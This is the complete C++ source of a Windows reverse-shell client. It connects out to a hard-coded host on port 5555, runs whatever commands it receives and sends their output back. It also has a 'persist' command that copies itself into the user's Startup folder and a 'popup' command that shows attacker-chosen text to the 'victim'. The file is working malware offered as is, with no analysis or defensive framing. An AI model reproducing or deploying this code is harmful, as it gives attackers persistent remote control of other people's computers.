#include <iostream>
#include <winsock2.h>
#include <windows.h>
#include <cstdio>
#include <cstring>

#pragma comment(lib, "ws2_32.lib")
using namespace std;

string returnPrompt();

int main() {
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        return 1;
    }

    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) {
        return 1;
    }

    sockaddr_in serverAddr;
    serverAddr.sin_family = AF_INET;
    serverAddr.sin_port = htons(5555);
    serverAddr.sin_addr.s_addr = inet_addr("192.168.7.34");

    if (connect(sock, (sockaddr*)&serverAddr, sizeof(serverAddr)) != 0) {
        return 1;
    }

    string initialPrompt = returnPrompt();
    send(sock, initialPrompt.c_str(), initialPrompt.length(), 0);

    char commandBuffer[1024];

    while (true) {
        memset(commandBuffer, 0, sizeof(commandBuffer));
        
        int bytesReceived = recv(sock, commandBuffer, sizeof(commandBuffer), 0);
        if (bytesReceived <= 0) {
            break;
        }

        string command(commandBuffer);
        string cleanCommand = command;
        
        while (!cleanCommand.empty() && (cleanCommand.back() == '\n' || cleanCommand.back() == '\r')) {
            cleanCommand.pop_back();
        }

        if (cleanCommand.rfind("cd ", 0) == 0) {
            string path = cleanCommand.substr(3);
            
            if (!SetCurrentDirectoryA(path.c_str())) {
                string err = "The system cannot find the path specified.\r\n";
                send(sock, err.c_str(), err.length(), 0);
            }
            
            string prompt = returnPrompt();
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue; 
        }

        if (cleanCommand == "exit") {
            break; 
        }

        if (cleanCommand == "persist") {
            char appdataPath[1024];
            char currentPath[1024];
            
            GetModuleFileNameA(NULL, currentPath, sizeof(currentPath));
            GetEnvironmentVariableA("APPDATA", appdataPath, sizeof(appdataPath));
            
            string destPath = string(appdataPath) + "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\client.exe";
            
            if (CopyFileA(currentPath, destPath.c_str(), false) == 0) {
                string err = "[-] persistence failed!\r\n";
                send(sock, err.c_str(), err.length(), 0);
            } else {
                string success = "[+] persistence succeeded!\r\n";
                send(sock, success.c_str(), success.length(), 0);
            }
            
            string prompt = returnPrompt();
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand.rfind("popup", 0) == 0) {
            string textFromAttacker;
            
            if (cleanCommand.length() > 6) {
                textFromAttacker = cleanCommand.substr(6);
            } else {
                textFromAttacker = "your device has ran into an error!";
            }

            MessageBoxA(NULL, textFromAttacker.c_str(), NULL, MB_ABORTRETRYIGNORE);
            
            string msg = "[+] Popup executed on victim!\r\n";
            send(sock, msg.c_str(), msg.length(), 0);
            
            string prompt = returnPrompt();
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue; 
        }

        FILE* pipe = _popen(commandBuffer, "r");
        if (pipe != NULL) {
            char outputBuffer[1024];
            
            while (fgets(outputBuffer, sizeof(outputBuffer), pipe) != NULL) {
                send(sock, outputBuffer, strlen(outputBuffer), 0);
            }
            
            _pclose(pipe);
            
            string prompt = returnPrompt();
            send(sock, prompt.c_str(), prompt.length(), 0);
        }
    }

    closesocket(sock);
    WSACleanup();
    return 0;
}

string returnPrompt() {
    char cwd[1024];
    GetCurrentDirectoryA(sizeof(cwd), cwd);
    return string(cwd) + "> ";
}